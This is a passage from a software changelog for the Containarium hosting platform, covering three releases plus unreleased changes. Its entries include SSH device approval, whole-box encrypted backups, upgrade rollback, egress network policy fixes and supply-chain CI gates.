- **The sentinel's unauthenticated `/status` shows primary auth health as counts, never pool names** (#3004). This changes a shipped response shape: the `primary_auth_health` list (added in #2892, with a `pool` per entry) is gone, replaced by `primary_auth_counts` with `ok`, `failing_401` and `unknown` counts. `unknown` is a live registered primary with no auth record (for example after a sentinel restart). `unattributed_auth_failures` is unchanged. Which primary is failing is on the new `GET /sentinel/primary-auth-health`, which needs a request signed with the sentinel ADMIN secret (`CONTAINARIUM_SENTINEL_ADMIN_SECRET`, held by the operator, not by daemons, so the daemon AUTH secret cannot read the pool inventory) and answers 401 without one. A refused read of it is not counted as a primary's 401. Anything that read pool names from `/status` must move to that route. Attribution is unchanged. The code comment and the rotation runbook now say plainly that `failing_401` can be a false alarm caused by any bad-signature request from the primary's address, and must be confirmed in the logs before a secret is rotated.

### Removed

- **The bridge-DNS status surface is gone** (#2733, slice B of #2263). Removed: the `GetBridgeDNSStatus` RPC (`GET /v1/system/bridge-dns`) with its `BridgeDNSState` enum and request/response messages, the `containarium bridge-dns status` command, the `bridge_dns_status` MCP tool, the `bridge_dns_*` gauges and the built-in `bridge_dns_alerts` group (`BridgeDNSOutOfSync`, `BridgeDNSReconcilerStale`, `BridgeDNSDriftRepeating`). Boxes now reach their own exposed apps through the kernel hairpin rule (#2732), so the record these reported on is being retired. Scripts, dashboards or alert routes that used any of them must drop them; the endpoint is no longer routed and the MCP tool list has one tool fewer. The reconciler and the `--bridge-dns-*` / `--dns-passthrough-host` flags are covered by the next entry (#2734). The proto breaking-change gate waives only these deletions (`breaking.ignore_only` in `buf.yaml`, scoped to the two files).

- **The daemon no longer writes or reconciles the bridge DNS record, and removes an old one on upgrade** (part of #2734, slice C of #2263). Boxes reach this host's own apps by public name through the kernel hairpin rule (#2732), so the bridge DNS reconciler, the first-install write of `address=/<base-domain>/<core-caddy-ip>` to `incusbr0`'s `raw.dnsmasq` and the `--ssh-host` / `--dns-passthrough-host` carve-outs are removed. On start, a daemon with a base domain removes an `address=/<base-domain>/<ip>` line, and with it every `server=/<h>/#` line for `--ssh-host` or for a name at or under the base domain. Every other line is kept exactly as it was, and the key is unset if nothing is left. Nothing happens when no `address=/<base-domain>/` line is present, or when no base domain is configured, which includes a correctly brought-up BYOC backend. `--ssh-host` itself is unchanged: it still sets `Container.ssh_host`. The Terraform spot template stops passing `--dns-passthrough-host`, and the BYOC bring-up runbook is updated.

### Deprecated

- **`--bridge-dns-reconcile`, `--bridge-dns-create` and `--dns-passthrough-host` are hidden and do nothing** (part of #2734). They are still accepted, with a deprecation warning at start, because deployed systemd units pass them and an unknown flag would stop the daemon from starting. Remove them from your units; they will be deleted one release later (#2735). A blank or malformed `--dns-passthrough-host` no longer fails at boot. The Terraform `dns_passthrough_hosts` variable is likewise ignored.

### Fixed

- **The sentinel startup scripts verify the sshpiperd tarball's sha256 before extracting it** (#3103). Both `startup-sentinel.sh` scripts under `terraform/` now check the v1.6.1 release tarball against the same sha256 `ssh-ban.yml` pins, and a mismatch fails the boot step. `scripts/ci/check-sentinel-sshpiper-checksum.sh` runs in the `workflow-lint` lane and fails if either script lacks the check or the three values differ. `docs/security/BUILD-SUPPLY-CHAIN.md` drops the known-gap wording.

### Documentation

- **The sentinel unit does not pass `--sshpiper-config` to `ssh-authz-plugin` in enforce mode** (#2843, clarifies #2741). The 0.110.0 entry for #2815 says enforce mode reads `--sshpiper-config`; the flag defaults to `/etc/sshpiper/config.yaml`, the file the yaml plugin reads, so the Terraform unit leaves it out and needs no change when you turn `ssh_authz_enforce` on. An older binary accepts that unit and keeps the old deferring enforcement until it is upgraded.

### Security

- **The ssh-authz device-approval poll is bounded per login and per source IP, stops when the client drops, and audits prompts never answered** (#3084, follow-up to the #3073 review). The enforcing `ssh-authz-plugin` now admits at most 3 connections per login and 10 per source IP to the approval stage at once; past a cap the login is refused as `APPROVAL_PENDING` with a `denied` record and a log line naming the cap, and nothing waits for a slot. sshpiperd does not touch the client connection while a plugin callback runs, so before each re-poll the plugin sends a keyboard-interactive request with no prompts, which the client answers silently; a dropped client makes it fail in sshpiperd, whose connection-end notice stops that client's poll after at most one more `Authorize` call instead of the remaining 60 seconds. A connection that offered the pending key and ended without answering the prompt (`BatchMode=yes`, or a user who walked away), or whose stored approval expired unanswered, now gets a `denied` record with `APPROVAL_PENDING`. The approval URL's host is logged as `approval_host=`; there is no allow-list, and the id, code and path are still not logged. `docs/SENTINEL-SSH-AUTHZ.md` documents these bounds, that an approved session's record keeps `auth_method=publickey`, and that a key offered again after a refusal gets a fresh 60-second window within crypto/ssh's default of 6 attempts per connection. The daemon and cloud halves keep their own bounds (a separate issue). The real-chain lane gains `TestIntegrationEnforceDeviceApprovalClientDropStopsPolling`.

### Fixed

- **A whole-box backup no longer loses a file whose first name is in an excluded directory** (part of #2801, follow-up to #3099). In a tar the first name carries the content and later names are hard links. When that first name was under `/tmp`, `/var/tmp`, `/var/cache` or `/run`, the filter dropped the kept name's link too, so the file disappeared from the backup and from the manifest. Dropped regular files are now set aside in a spill file in the backup directory. Each file is a separate age segment, encrypted to an identity held only in memory, and the spill is deleted when the backup ends. The first kept name is written as a regular file and listed in the manifest's `files`. Later kept names link to it and are listed in `links`. A link inside an excluded directory is still dropped. The `backup create --box` help now says that the one 256 GiB limit bounds both the uncompressed content and the stored archive. The real-Incus lane's export/import and box-backup tests now wait for the box to finish booting before writing probes. `systemd-tmpfiles` empties `/tmp` at boot (Ubuntu's `tmp.conf` marks it `D`), so a probe written during boot could vanish before the export, which made the #3072 test flaky.

## [0.119.0] - 2026-10-26

### Added

- **`--github-tag` refuses a release older than the running daemon unless `--allow-downgrade`** (#3059). `TriggerUpgrade` has a new `allow_downgrade` field; `containarium backends upgrade --github-tag` has the matching `--allow-downgrade` flag, and the `upgrade_backend` MCP tool now takes `github_tag` and `allow_downgrade`. An older tag is refused on the RPC with `FAILED_PRECONDITION` before any download. Only a comparison where both the running version and the tag parse as semver can refuse: `latest`, dev builds and unparseable versions are not blocked, and a pre-release is older than its release. The sentinel-served path is unchanged. Rolling back with an older tag now needs `--allow-downgrade`; `docs/UPGRADE-AND-ROLLBACK.md` is updated.
- **`containarium backup create <username> --box`: back up a whole box** (part of #2801, the create path). A `BACKUP_SCOPE_BOX` create now runs instead of answering `UNIMPLEMENTED`. The daemon exports the box through the Incus seam, which reads a point-in-time snapshot on ZFS, so a running box is fine. It drops the contents of `/tmp`, `/var/tmp`, `/var/cache` and `/run` and keeps the directories. File modes, symlinks and xattrs (file capabilities included) are kept. It adds a manifest of SHA-256 digests for every regular file, plus Incus's `index.yaml` and `backup.yaml` (the box's config and devices), as the archive's last entry, inside the encryption. The archive is encrypted under the named key mode and stored at the usual LOCAL or GCS destination as `<username>-box-<timestamp>.box.tar.gz.age`. The record has engine and scope BOX. Plaintext is refused for BOX, in the CLI (`--key-mode` is required) and in the daemon. The database and hook flags are usage errors with `--box`. BOX backups have their own cap, 256 GiB by default (`CONTAINARIUM_BACKUP_BOX_MAX_BYTES`), separate from the 16 GiB dump cap. Like the dump cap, it bounds both the stored archive and its uncompressed content, so a box of zeros or a sparse file cannot make the daemon decompress without limit. Only zero padding (at most 1 MiB) may follow the tar end marker. A free-space pre-flight runs before the export: it checks the box's disk usage against the backup directory and Incus's staging directory (`CONTAINARIUM_INCUS_BACKUPS_DIR`, default `/var/lib/incus/backups`), counting both together when they share a filesystem. Running out of room is `RESOURCE_EXHAUSTED`. The archive streams from the export to the staged ciphertext, so memory does not grow with box size. The manifest holds about a hundred bytes per file. `backup restore` and `backup verify` refuse a BOX record until the whole-box restore and verify land (#2801, #2802). The real-Incus lane gains `TestIntegrationIncusBoxBackup`: it backs up a running ZFS box, checks the ciphertext, the excludes and the manifest digests, then imports the filtered archive and compares files.
- **SSH device approval on the same connection, in the sentinel's enforcing authz plugin** (part of #2526). When the daemon answers `DENY APPROVAL_PENDING` with an `SSHDeviceApproval`, `ssh-authz-plugin --ssh-authz-enforce` keeps the login open. Once the key has signed, publickey partially succeeds and keyboard-interactive shows `Approve this device at <url>, code <code>` with one prompt. After Enter the plugin polls `Authorize` with `approval_id`: `ALLOW` opens the session. `APPROVAL_DENIED`, any other denial, a poll error, `expires_at` or a 60-second cap from the first `PENDING` refuses the login and writes a `denied` record. The approval is kept by connection, never in sshpiperd metadata, and is cleared by every new key offer, so only the key that signed can be approved. URLs other than `https` and control characters in the code are refused. Non-interactive clients are refused; there is no banner-only fallback. Certificates and audit-only mode never prompt; audit-only logs and defers. The approval id and code are never logged. The cloud approval page is separate and not yet deployed.

### Fixed

- **`deploy-binary.sh` keeps the previous binary and checks health; the Helm lane tests rollback** (#3060). On the sentinel and primary the script now keeps the binary it replaces as `containariumd.old`, waits for the unit to become healthy (`PRIMARY_HEALTH_URL`, default `http://localhost:8080/health`; the sentinel checks the unit is active, or `SENTINEL_HEALTH_URL`), and on failure puts `.old` back, restarts, and exits non-zero so the rollout stops. The remote step lives in `scripts/lib/deploy-install.sh`; `scripts/test-deploy-binary-rollback.sh` runs it against fake `systemctl`/`curl` in the `security` workflow. `scripts/ci/helm-install-upgrade.sh` now runs `helm rollback` to the baseline revision after the upgrades and requires the baseline images to serve again and the rollback to be recorded as a new deployed revision. `docs/UPGRADE-AND-ROLLBACK.md` drops the two matching limits.
- **An agent run that changed files but ended without a final message is asked once for its final JSON** (part of #2513). Such a run used to fail at once, with its work on disk. The agent-runtime now sends one follow-up message in the same conversation: the Claude engine resumes the SDK session, the Codex engine runs a second turn on the same thread, and the Gemini engine replays the conversation with no tools mounted. The journal gets a `re-prompting once for the final JSON` status row. If the reply is empty too, the run exits 1 and `artifact.json` records the reason, which the daemon carries into the dispatch failure. The runtime never builds a result from the changed files. File changes are detected from the `write_file`, `move_file` and `delete_file` tool calls and Codex `file_change` items; a run that edits files only through `shell_exec` is not re-prompted. A run that changed no files and returned nothing fails as before.
- **The app buildpack defaults Node.js apps to Node 22, not EOL Node 20** (#3100). Node 20 gets no fix for CVE-2026-111497 (Brotli decoder out-of-bounds write); 22.23.4 and later are patched. Apps built without an explicit `NodeVersion` now get `node:22-alpine`, and the sample Dockerfiles in `docs/BUILDPACKS.md` and `docs/APP-HOSTING.md` match. Apps that pin a version are unchanged.
- **The air-gapped release bundle can no longer ship an empty `apt/`, and its build now fills it** (#3061). `scripts/bundle/download-deps.sh` filtered apt's errors and discarded the exit status, so a release bundle shipped with no `.deb` files from a green job. Two things broke the download: apt-rdepends' virtual names aborted the single `apt-get download`, and `incus-extra` exists only in the Zabbly repo, which the runner never added. The apt step now takes its install set from apt's own resolver against an empty dpkg status, so providers of virtual names are included. It downloads exactly those `name=version` pairs, checks every exit status, and proves the result: a `.deb` for each requested package, and every `Depends`/`Pre-Depends` met inside the bundle. The new `scripts/bundle/add-zabbly-repo.sh` adds the Zabbly Incus repo with its key pinned by fingerprint. `build-bundle.sh` fails when the cache holds no `.deb` (dev opt-out: `BUNDLE_ALLOW_EMPTY_APT=1`). The release `build-bundle` job runs on `ubuntu-24.04` and checks the tarball's `tar tzf` listing with `scripts/bundle/check-bundle-content.sh` before upload. The offline installer errors on an empty `apt/` unless `--skip-apt` is passed. Nothing produces a base image yet, so the bundle no longer has an `images/` directory and the installer drops the base-image import step (`--skip-base-image` is accepted and ignored). A new `offline-bundle` lane runs the stubbed tests of each gate and the real apt download.
- **The tenant sshpiperd units raise the login grace to 90 seconds** (part of #2526). `sshpiper.service.tmpl` and the GCE sentinel startup script pass `--login-grace-time 90s` to sshpiperd, whose default of 30 seconds is shorter than the 60-second device-approval cap of the enforcing `ssh-authz-plugin`; without it sshpiperd would drop a login while the user approves the device.

## [0.118.0] - 2026-10-26

### Fixed

- **A control-plane egress soak is no longer enforced on a cloud-managed host** (#2994). The host's sink for control-plane policy batches dropped `egress_mode`, so a tenant with `mode=ENFORCE, egress_mode=LOG_ONLY` (a narrowed allow-list under observation, cross-tenant traffic still dropped) had its egress list enforced. The vendored contract now carries `egress_mode` (field 7, same number as the control plane's) and the sink stores it; unset, or a value this host does not know, still follows `mode`. The allow-list-only preset half shipped in #3013.
- **`network-policy status` now says when the host's kernel cannot run egress enforcement** (#2972). A kernel below 6.6 cannot attach the egress program (TCX), and nothing said so. The status lists the uncovered path `KERNEL_UNSUPPORTED` in every state, including when no enforcer is running (the usual shape of such a host), and `containarium network-policy status` prints it. A kernel release that cannot be read or parsed (and any non-Linux host) is unknown and is not reported as unsupported. `containarium doctor` already reported this (#2982).
- **An upgrade rollback leaves a log, and a passing `/health` no longer deletes the only rollback binary** (#3058). The detached upgrade watchdog had no stdout or stderr, so an automatic rollback left no trace; it now appends to `upgrade-watchdog.log` in the binary's directory (mode 0600). After a healthy `/health` the previous binary is renamed from `.old` to `.prev` instead of deleted, and stays until the next upgrade's healthy check replaces it. `docs/UPGRADE-AND-ROLLBACK.md` drops the two matching limits and gains a manual restore from `.prev`. The automatic rollback on a failed check still restores `.old`.
- **The installers open 50051/tcp in ufw only with `--mtls`; the offline-install README and VERIFY guide match the release** (#3063). `hacks/install.sh` and `hacks/offline-install/install.sh` opened the gRPC port although the daemon serves no external gRPC listener without `--mtls`. Both now take `--mtls` and leave the port closed otherwise (22 and 8080 are unchanged). The offline-install README uses the Makefile's `BUNDLE_VERSION` / `BUNDLE_OS` / `BUNDLE_ARCH` and names no release version, and `docs/VERIFY.md` no longer promises a `bundle.sbom.json` the release does not produce (bundle SBOM and signing are tracked in #2561 and #2785). `scripts/ci/check-offline-install-version.sh` now gates the README too, and `scripts/ci/check-install-firewall.sh` proves both branches against a stubbed `ufw`; each has a self-test that must fail on seeded breakage.
- **Proof Pack generation edge cases** (#2836). A box without coreutils `timeout` now yields a `NO_COMMANDS` pack for a repository with nothing to run; it is an error only when a step would run. A `test:` value or step field that YAML reads as a bool or number (`test: false`, `run: true`, `name: 123`) is now a parse error naming the line, instead of being coerced to a string and run. A step's output capture file is opened on file descriptors and unlinked before the step runs, so a step that deletes the temp file keeps its exit code and log.
- **A GCS anchor bucket whose retention lock is shorter than 365 days now warns** (#2957). `RetentionLockWarning` used to stay silent for any locked policy; it now also warns, naming the actual period and the 365-day minimum, when the lock is shorter, and when the period cannot be parsed. The startup check and `verify-anchor` share the function, so both show it.
- **An incomplete egress allow-list is reported for a tenant with no running box** (#3051). The `EGRESS_ALLOWLIST_INCOMPLETE` flag from #2983 was attached through the tenant's running boxes, so it was lost in two cases: a failed add for a tenant with only stopped boxes (whose allow-list is still written), and a failed removal after a tenant's policy and last box were gone, which leaves destinations allowed that no policy allows. The flag is now recorded per tenant, keyed by the tenant id of the failed entry. The enforcer keeps a tenant's name for as long as the tenant has entries installed. `network-policy status` lists the uncovered path when the state is `NOT_LOADED` too. Other tenants' status is unchanged.
- **The network-policy reconcile loop no longer hammers Incus on an idle backend** (#3050). The enforcer ran a full reconcile pass on every event-bus message, including traffic and security-finding events, so a busy bus drove passes back to back (each one an Incus request per instance plus a state request per instance). The enforcer and the shared container-event kick (core guard, tenant guard, bridge DNS) now wake only on container topology events (created, deleted, started, stopped, state-changed), with a 2 s trailing debounce: a burst of events is one pass. The 10 s timer is unchanged. Each pass now lists instances with one recursive Incus request (`ListContainersFull`, `recursion=2`) instead of 1 + 2N requests. New metrics: `containarium.netpolicy.reconcile_passes_total` (by `trigger`: initial, timer, event) and `containarium.netpolicy.reconcile_passes_per_minute`.
- **`network-policy status` no longer reports a tenant's egress allow-list as complete when it is not** (#2983). When a reconcile pass fails to add or remove an allow-list entry, the tenant's status now lists the new uncovered path `EGRESS_ALLOWLIST_INCOMPLETE` (the box state stays `LOADED`: the boxes are loaded, the list is not what the policy says). A failed removal counts too, since it leaves a destination allowed that the policy no longer allows. Only the tenant that owns the failed entry is marked, and the entry is retried on the next pass. `containarium network-policy status` prints it with the other uncovered paths.
- **`TriggerUpgrade` and `GetUpgradeStatus` now enforce a token scope, not just the admin role** (#3057). A scoped admin token could previously start or poll a backend upgrade over REST or gRPC regardless of its scopes, because the `containers:write` mapping for `upgrade_backend` was enforced only in the MCP server. `TriggerUpgrade` (including the peer-forward path) now requires `containers:write` and `GetUpgradeStatus` requires `containers:read`; the wildcard scope and tokens with no scopes claim still pass. `docs/UPGRADE-AND-ROLLBACK.md` is updated.

### Added

- **Incus export/import seam for whole-box backups** (part of #2801). `incus.Backend` gains `ExportInstance` and `ImportInstance`. Both stream the Incus instance backup tarball through the Go client with no host temp file on the daemon's side. On a server without the `direct_backup` extension (Incus 6.0 LTS), the export goes through a stored Incus backup that has an expiry and is deleted when the stream closes. The export is portable (non-optimized), leaves out snapshot history, and works on a running box. The import requires a new name and leaves the box stopped. Proto: additive `BACKUP_ENGINE_BOX = 3`. The real-Incus lane (`incus-create.yml`, which now also triggers on `pkg/core/backup/**`) runs `TestIntegrationIncusExportImport`: it exports a running ZFS-backed box, deletes it, imports it under a new name, and compares file digests. No user-facing command yet; the create and restore paths come in later PRs.
- **`containarium sprint list` and `containarium sprint board`** (#3062). The CLI counterpart of the `sprint_list` and `sprint_board` MCP tools; both now call the same `internal/client` functions and formatters, so the output matches. `--org` is required; `board` also takes `--project`, `--number` and `--provider github|gitlab`. NOT_ENABLED, NO_MIRROR_YET and PROVIDER_NOT_SUPPORTED print the state and exit 0, a REJECTED mirror exits non-zero, and a standalone daemon (route not found) reports that sprint boards need a hosted control plane. The MCP tools and their schemas are unchanged.
- **Platform MCP gains `sprint_board` and `sprint_list`**. Read-only tools over a hosted control plane's sprint board mirror (`GET /v1/orgs/{org_id}/sprints` and `/sprints/board`). `sprint_board` returns the rendered markdown plus the board summary; NO_MIRROR_YET, NOT_ENABLED and PROVIDER_NOT_SUPPORTED are normal results and REJECTED is an error. Both require `tracker:read`. A standalone daemon does not serve these routes. The CLI counterpart is `containarium sprint list|board` (#3062).
- **Docs claims-hygiene gates** (#2558). `make docs-gates` and the `docs-claims` workflow now fail when a README security claim has no coverage in `docs/security/CLAIMS.md` (`scripts/ci/check-claims.sh`), when docs name public IPs, Tailscale hosts or non-generic `<name>-container` tokens (`scripts/ci/check-doc-names.sh`, exceptions in `scripts/ci/doc-names.allow`), or when a design doc has no Status line (`scripts/ci/check-design-status.sh`). Each gate has a `--self-test` with seeded failures. The two `Not verified` CLAIMS rows are resolved: denied egress is audit-logged (linked to its tests), the Kubernetes box token claim is marked design-only. README wording for tenant isolation, the eBPF egress policy and pool isolation now matches the evidence; example addresses in the scaling and deployment guides are RFC 5737 documentation addresses.
- **A tracker-dispatched PR carries its sealed Proof Pack** (#2798, part 2 of 2). Before `SubmitTrackerChange` pushes, the daemon does three things:
  - it generates the run's Proof Pack in the run's box;
  - it checks that the pack ran at the submitted head;
  - it seals the pack into the audit chain.

  The pushed branch gets one extra commit adding the sealed pack as `.containarium/proof-pack.json`, and the PR description carries `sha256:<digest>`, the pack status and the seal's audit row. If the pack cannot be generated or sealed, the submit fails before anything is pushed. A `FAILED` pack is still attached. `submit.PushSpec` gains `Files` / `FilesMessage`: files committed on top of the bundle's head in the host-side bare repository, through a private index, with paths checked. The submit now takes as long as the repository's tests.
- **engineer-crew produces a Proof Pack in a box other than the coder's** (#2799, part 2). The new `test-runner` skill is engineer-crew's `pack_producer`. Its box is provisioned with the run's checkout and no credentials. After the reviewer returns the final files, the daemon writes them into that checkout and runs the repository's test commands there with `proofpack.Generate`. The outcome is on the run result as `CrewRun.proof_pack`: status, producer and coder box, pack digest, base commit, the files written, or the error. A failed pack does not fail the run; the pack, not the coder's `tests_run`, is what the PR opener should gate on. The task-graph path gives a crew node's producer its own instance box.
- **A Proof Pack can be sealed into the audit hash chain and verified** (#2798, part 1 of 2). `proofpack.Seal` appends one `proof_pack.seal` row to the existing audit chain. The row holds the pack digest, a header digest and a digest per step, and the existing chain hashes it like any other row: no new hashing scheme. `containarium proof-pack verify <pack.json>` is a server-side, direct-Postgres command, like `audit verify`. It recomputes the digests, checks the seal row and the chain from that row to the tip, and names the first step (or the header) that no longer matches. A pack still verifies after retention purges older rows of the chain. Once the seal row itself is purged (gateway-logs window, 90 days by default in enforce mode), `verify` reports that instead of reporting tampering. New proto messages `SealedProofPack`, `ProofPackSeal` and `ProofPartDigest`; `audit.Store` gains `Append` (`Log` returning the row id) and `ChainEntryAt`. Attaching the sealed pack to the tracker-dispatched PR comes in part 2.
- **Crews declare a typed role per member, and the pack producer can never be the coder** (#2799, part 1). `Crew` gains `roles`, a `CrewRole` (`CODER`, `PACK_PRODUCER`, `REVIEWER`) for each entry of `skill_ids`, set in `crews.yaml` as `roles: [coder, reviewer, pack_producer]`. `RunCrew` and task-graph validation reject a crew whose `PACK_PRODUCER` is the coder's skill or would run in the coder's box, a producer with no coder, a second coder or producer, and a producer that is not the last member of a `PIPELINE` crew. The producer is not an A2A peer: no hop is sent to it and no `allowed_peers` edge to it is required. `engineer-crew` now declares `[coder, reviewer]`; the member that runs its tests and produces the Proof Pack comes in the next part.
- **CI holds the retention document's figures to the code, and the air-gapped guide to no pinned version** (part of #2557). `internal/retention/docfigures_test.go` checks every day count in `docs/security/DATA-FLOW-AND-RETENTION.md` against `internal/retention` (class defaults, `MaxDays`, `MaxRemovePerStore`, the inventory's enforced defaults). Figures owned by other packages are listed by exact phrase, and any figure in neither list fails. Twelve seeded mutations are its self-test. `scripts/ci/check-offline-install-version.sh` (new `offline-install-doc` lane, with a seeded self-test) fails if `hacks/offline-install/docs/INSTALL.md` names a release version. INSTALL.md is refreshed: it points to the shipped cosign signatures, drops the never-read `config.yaml`, the bundle-age warning that does not exist and the unmeasured install time, and notes that release bundles currently ship empty `apt/` and `images/`. The data-flow page records that evidence bundles are not stored by the daemon (decision on #2879).
- **Deployment modes page: hosted, BYOC and air-gapped diagrams with a host prerequisites checklist** (part of #2557). `docs/architecture/deployment-modes.md` shows, in Mermaid, the trust boundaries, control-plane and data-plane traffic, and what crosses the network for each mode, describing only what this repository's code does. It lists the host prerequisites from the installers and `internal/hostcheck`, each marked enforced, warned, installed or not checked, with its source path. Sizing is marked TBD until there is measured data. Docs only.
- **An upgrade and rollback runbook, with its commands and links checked in CI** (part of #2563). `docs/UPGRADE-AND-ROLLBACK.md` covers the upgrade and rollback mechanisms that exist today, citing the source path for each step: sentinel auto-update, `backends upgrade` with or without `--github-tag`, the upgrade watchdog, snapshot rollback, database backup and restore, and `containariumd recover`. It also lists who can run each step under the current RBAC, gives an RTO/RPO table where every figure is TBD until a drill measures it, and repeats the supported-release policy. `docs/DRILL-RECORD-TEMPLATE.md` lists what to record for a backup/restore drill and for an upgrade-and-rollback drill. No drill has been run. `SECURITY.md` states the Partner Release policy: a 12-month security-fix window from Partner Release 1.0. `internal/cmd/runbook_drift_test.go` fails when either page names a `containarium`/`containariumd` verb or flag missing from the cobra tree, or has a broken link or anchor. It also fails when the policy block differs between `SECURITY.md` and the runbook. Seeded fixtures prove each check can fail. Docs and tests only.
- **`BackupService` has a whole-box scope in its contract** (#2800, slice 1 of #2372). `CreateBackupRequest.scope` and `BackupRecord.scope` take a new `BackupScope` enum: unset or `DATABASE` is today's database backup, unchanged for every existing client and stored record. `BOX` names the whole box by `username`. A BOX request is refused with `INVALID_ARGUMENT` when it carries a database `connection`, a `hook` or a `hook_format`, or no explicit `key_mode`: plaintext is not allowed for BOX, so it must be MANAGED, AGE_RECIPIENT or BOTH. It reuses `BackupDestination` and `BackupKeyMode` unchanged. A valid BOX request currently answers `UNIMPLEMENTED` without touching a container; the data path lands in #2801. Records now report `scope: DATABASE`. The design note in `docs/architecture/container-snapshots.md` lists what a box backup includes and excludes. Additive field numbers only.

## [0.117.0] - 2026-10-25

### Added

- **`.github/CODEOWNERS` and an admin script for the supply-chain repository settings** (#2792, part of #2649). CODEOWNERS names the two repository admins on the 11 build and dependency paths decided on #2649. `scripts/admin/apply-repo-settings.sh` (dry run by default, `--apply` for an admin) sets code-owner review, stale-review dismissal, conversation resolution, a read-only default token, the action allow-list with SHA pinning, secret scanning, push protection and Dependabot security updates, preserving the required status checks and enforce-admins; the runbook is `docs/security/REPO-SETTINGS-RUNBOOK.md`. CI checks CODEOWNERS coverage and the script. Nothing is changed on the live repository until an admin runs `--apply`.
- **`SubmitTrackerChangeFiles` opens a change request from a file set, with no run box** (#3005). `POST /v1/tracker/connections/{username}/{connection}/changes:files` (CLI: `containarium tracker change submit-files <username> <connection> <issue> --title ... --file <repo-path>=<local-file>`) takes whole files instead of bundling a box. The daemon fetches the base branch (`base_ref`, or the project's default branch) from the connection's remote into a fresh temporary repository on the host using the broker credential (same hardened git environment as the bundle path; the credential stays in a header, never a URL or argv), commits the files with the platform identity and stamp, pushes `head_branch` without force (empty: a daemon-chosen branch stable for the same username, connection, issue and title), and opens the change exactly as `SubmitTrackerChange` does. It needs `tracker:write` on the tenant, not a run-scoped token, and is audited as `tracker.submit_change_files`. Paths must be clean and repo-relative (no `..`, no leading `/`, no `.git`), the total content is capped at 50 MiB, and the head branch must differ from the base. Retrying an identical request on the same base reproduces the same commit, so the push is a no-op instead of a rejected non-fast-forward.
- **The dispatch row names the change request its run submitted** (#3001). `SubmitTrackerChange` records the opened pull / merge request on the `tracker_dispatches` row that started the run (matched by run id), and `ListTrackerDispatches` / `TrackerDispatch` expose it as `change_url` and `change_number` — empty / zero until the run submits one. A control plane mirroring the listing can link the change without reading the provider itself. A run the dispatcher did not start has no row to annotate; the submit succeeds as before and the miss is logged.
- **An end-to-end lane proves the split egress mode with the enforce switch on** (#2981). A new `split-egress-e2e` job in the two-org fence-probe workflow starts a real daemon with `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1`, the real eBPF object and Postgres, and runs `scripts/netpolicy-split-egress-e2e.sh` against two tenant boxes. With tenant A at `mode=enforce, egress_mode=log_only`, A→B is dropped and A→an unlisted host passes, audited as `deny_logged`. In the reverse split, A→the unlisted host is dropped (`deny_dropped`) and A→B follows `mode`. Tenant B is never dropped. In both splits the tenant-wide fallback would give the opposite audit label, so the label proves the program's verdict byte. The existing observation-only job is unchanged. Test-only; no production code changed.
- **Claude and Codex runs journal how the model's turn ended** (#2513, item 1). When a run ends without a final message, or ends any way but an ordinary finish, the run journal gets one `status` row: `model ended without a final message: …` or `model ended abnormally after its final message: …`. For Claude it names the SDK's `stop_reason`, `terminal_reason` and result subtype. For Codex, which reports no stop reason, it says whether `turn.completed` arrived. The row also carries the first 200 characters of the final message and, when the message is longer, its length. This is the row the Gemini engine already writes, so a run that edited files and returned no JSON can be diagnosed from its journal on every engine. No schema change: it is the existing `status` kind.
- **`crew plan --goal --repo` generates a validated TaskGraph without executing its nodes** (#2804). The planner runs as a skill in a box using the daemon's primary provider; invalid output and direct or crew-mediated planner self-assignment are rejected and the failure reason is saved in the run record. Both gRPC and HTTP clients are supported.
- **Dependency-change gate on every PR** (#2794, story 3 of #2649). Two new workflows, with checks `dependency review`, `go mod verify (readonly, sum.golang.org)` and `deps-guard (replace + checksum database)`:
  - `dependency-review` fails a PR that adds a dependency with a known vulnerability of severity high or above. Its licence summary is informational; the licence allow-list stays in `licenses.yml`.
  - `deps-guard` (`scripts/ci/deps-guard.sh`, PRs only) diffs `go.mod` against the PR base. It fails on a new or changed `replace` (an existing, unchanged one passes), and on a new or re-versioned module that sum.golang.org has no record of, or whose `go.sum` hash differs from it. It also fails on a `go.sum` that lists one module version twice with different hashes, and on a second `go.mod`, a `go.work` or a `vendor/` directory, which the gate does not read. Hard fail with no label; the only override is a code-owner approval of the PR, which takes effect once the code-owner settings from #2792 are applied. It does not run on pushes to `main`, so an approved override does not turn `main` red.
  - The `go mod verify` check (PRs and `main`) fails if `GONOSUMDB`, `GOPRIVATE`, `GONOPROXY` or `GOINSECURE` is set.
  - A sticky PR comment lists each new module with its age (the module proxy's publication time) and source. Modules younger than 14 days are in bold. Fork PRs get the same report in the job summary. The comment is advisory: it comes from the PR's own copy of the script, so the gate relies on code-owner review of `.github/**` and `scripts/**` (#2792). Text taken from the PR or the network is escaped, so it cannot add links, mentions, HTML or workflow commands.
  - The checksum-database lookup trusts TLS to sum.golang.org and does not verify the signed tree note; the go command verifies the tree on every download. Scope and limits: `docs/security/DEPENDENCY-CHANGE-GATE.md`.
  - CI's shared Go setup now sets `GOFLAGS=-mod=readonly` and `GOSUMDB=sum.golang.org` explicitly, and the lane runs `go mod verify`.

### Fixed

- **An older network-policy BPF object no longer reports a split egress mode it does not apply** (#2987). An object loaded from `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` that was built before `egress_mode` existed (#2974) reads that byte as padding and applies `mode` to the egress allow-list too. Before this fix, `network-policy status` still showed the requested egress mode. The loader now checks the object's BTF for a `policy_cfg.egress_mode` member. On an object without it, the daemon writes and reports the egress mode as `mode`, logs a warning at load, and logs a warning once for each tenant whose `egress_mode` differs from `mode`. Release builds embed a current object and are unaffected.
- **A tenant verifying its own backup no longer fails with `FAILED_PRECONDITION` (HTTP 400)** (#3028, regression from #2825). The isolated verifier container set PostgreSQL's `listen_addresses` with `pg_conftool set`, which writes `127.0.0.1` unquoted; PostgreSQL rejected the config as a syntax error and never started, so every `backup verify` whose target is the backup's own tenant failed on a real host. The verifier now writes a quoted `conf.d` drop-in (still loopback-only), and a failed restart reports the cluster log tail in the error. The backup scoped-token e2e now prints the HTTP status and response body of any failing request.
- **Sentinel tunnel tests no longer leave session goroutines running after they finish** (#3009, follow-up to #2963). Tests that started a `TunnelServer` never stopped it or waited for its goroutines, so `monitorSession` could fire after the owning test ended and write to the process-global logger or run `ip addr del` during a later test; a `waitForListener` probe connection was also left open, holding a handler goroutine for 10 s. The tunnel tests now close their sessions and wait for the server's goroutines on cleanup, and `TestFallbackToOwnListenerIsRefused` compares the goroutine count against a baseline taken at its start instead of a fixed 60, which failed under `-count` above 1. Production change: `TunnelServer` tracks the goroutines it starts and exposes `Wait()`; behaviour is otherwise unchanged.
